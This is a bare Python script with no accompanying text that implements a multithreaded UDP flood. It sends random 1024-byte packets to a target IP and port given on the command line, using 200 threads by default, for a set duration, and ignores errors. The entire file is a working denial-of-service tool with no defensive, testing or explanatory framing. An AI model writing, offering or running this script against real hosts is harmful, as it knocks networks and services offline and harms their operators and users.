import sys, socket, time, random, threading

def flood(ip, port, duration):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    data = random._urandom(1024)
    end_time = time.time() + duration
    while time.time() < end_time:
        try:
            sock.sendto(data, (ip, port))
        except:
            pass

def worker(ip, port, duration):
    while True:
        flood(ip, port, duration)

if __name__ == "__main__":
    ip = sys.argv[1]
    port = int(sys.argv[2])
    duration = int(sys.argv[3])
    threads = int(sys.argv[4]) if len(sys.argv) > 4 else 200
    for _ in range(threads):
        t = threading.Thread(target=worker, args=(ip, port, duration))
        t.daemon = True
        t.start()
    time.sleep(duration)
